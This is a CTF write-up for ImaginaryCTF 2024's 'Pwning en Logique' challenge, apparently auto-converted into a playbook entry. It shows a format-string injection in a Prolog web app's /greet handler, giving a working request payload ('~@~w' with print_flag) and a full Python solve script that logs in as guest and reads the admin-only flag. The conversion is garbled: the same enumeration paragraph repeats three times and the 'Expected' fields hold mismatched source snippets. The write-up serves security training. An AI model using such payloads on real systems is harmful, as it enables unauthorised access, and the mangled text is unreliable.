---
id: challenge-pwning-en-logique-8469f4
name: Pwning en Logique
description: Solved by: @siunam 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [pwning en logique, general, imaginaryctf 2024, pwning, logique]
tools: [burpsuite, python, strings, file]
artifacts: [.gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ae8cf137114b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Pwning en Logique

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ae8cf137114b.json` (`TECH-B014B9E5054EDCA3`)
**Source validation:** `imported`

## When to use

- Pwning en Logique
- general
- ImaginaryCTF 2024

## Steps

### 1. Enumeration

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this

```bash
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|14:04:05(HKT)]
└> file pwning_en_logique.tar.gz
pwning_en_logique.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10240
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|14:04:07(HKT)]
└> tar xvzf pwning_en_logique.tar.gz
server.pl
Dockerfile
```

**Expected:** :- use_module(library(http/http_dispatch)). [...] :- http_handler('/', index, []). :- http_handler('/login', login, []). :- http_handler('/greet', greet, []). :- http_handler('/flag', flag, []). ... :- use_module(library(http/http_session)). :- use_module(library(http/http_client)). :- use_module(library(http/http_parameters)). :- use_module(library(http/html_write)). [...] flag(_Request) :- content_type, (http_session_data(username(admin)), print_flag; print_access_denied). [...] content_type :

### 2. Enumeration (command 2)

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this Documented artifact: greet(Request) :- http_session_data(username(Username)), http_parameters(Request, [ greeting(Greeting, [default('Hello')]), format(Format, [default('~w, ~w!')]) ]), content_type, format(Format, [Greeting, Username]).

**Expected:** :- use_module(library(http/http_dispatch)). [...] :- http_handler('/', index, []). :- http_handler('/login', login, []). :- http_handler('/greet', greet, []). :- http_handler('/flag', flag, []). ... :- use_module(library(http/http_session)). :- use_module(library(http/http_client)). :- use_module(library(http/http_parameters)). :- use_module(library(http/html_write)). [...] flag(_Request) :- content_type, (http_session_data(username(admin)), print_flag; print_access_denied). [...] content_type :

### 3. Enumeration (command 3)

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this Documented artifact: ?- format('~w~w', ['Foo', 'bar']).

**Expected:** :- use_module(library(http/http_dispatch)). [...] :- http_handler('/', index, []). :- http_handler('/login', login, []). :- http_handler('/greet', greet, []). :- http_handler('/flag', flag, []). ... :- use_module(library(http/http_session)). :- use_module(library(http/http_client)). :- use_module(library(http/http_parameters)). :- use_module(library(http/html_write)). [...] flag(_Request) :- content_type, (http_session_data(username(admin)), print_flag; print_access_denied). [...] content_type :

### 4. Exploitation

With the above information, we can now exploit the format string vulnerability to get the flag! Login as guest account Send the following request to get the flag Or run the following solve script: Flag: <REDACTED_FLAG> Documented artifact: GET /greet?greeting=print_flag&format=~@~w HTTP/1.1

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|15:19:28(HKT)] └> python3 solve.py [+] We got the flag! Flag: <REDACTED_FLAG>

### 5. Exploitation (command 2)

With the above information, we can now exploit the format string vulnerability to get the flag! Login as guest account Send the following request to get the flag Or run the following solve script: Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.GUEST_CREDENTIALS = 'guest'
        self.PRINT_FLAG_FUNCTION_NAME = 'print_flag'
        self.FORMAT_PAYLOAD = '~@~w'
        self.FLAG_REGEX = re.compile('(ictf\{.*?\})')

    def login(self):
        url = f'{self.baseUrl}/login'
        data = {
            'username': self.GUEST_CREDENTIALS,
            'password': self.GUEST_CREDENTIALS
        }

        self.session.post(url, data=data)

    def getFlag(self):
        url = f'{self.baseUrl}/greet'
        parameters = {
            'greeting': self.PRINT_FLAG_FUNCTION_NAME,
            'format': self.FORMAT_PAYLOAD
        }

        responseText = self.session.get(url, params=parameters).text
        match = re.search(self.FLAG_REGEX, responseText)
        if match is None:
            print('[-] Unable to read the flag')
            exit(0)

        flag = match.group(0)
        print(f'[+] We got the flag! Flag: {flag}')

    def solve(self):
        self.login()
        self.getFlag()

if __name__ == '__main__':
    baseUrl = 'http://localhost'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|15:19:28(HKT)] └> python3 solve.py [+] We got the flag! Flag: <REDACTED_FLAG>

## Placeholders to review

`HKT`, `GUEST_CREDENTIALS`, `PRINT_FLAG_FUNCTION_NAME`, `FORMAT_PAYLOAD`, `FLAG_REGEX`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
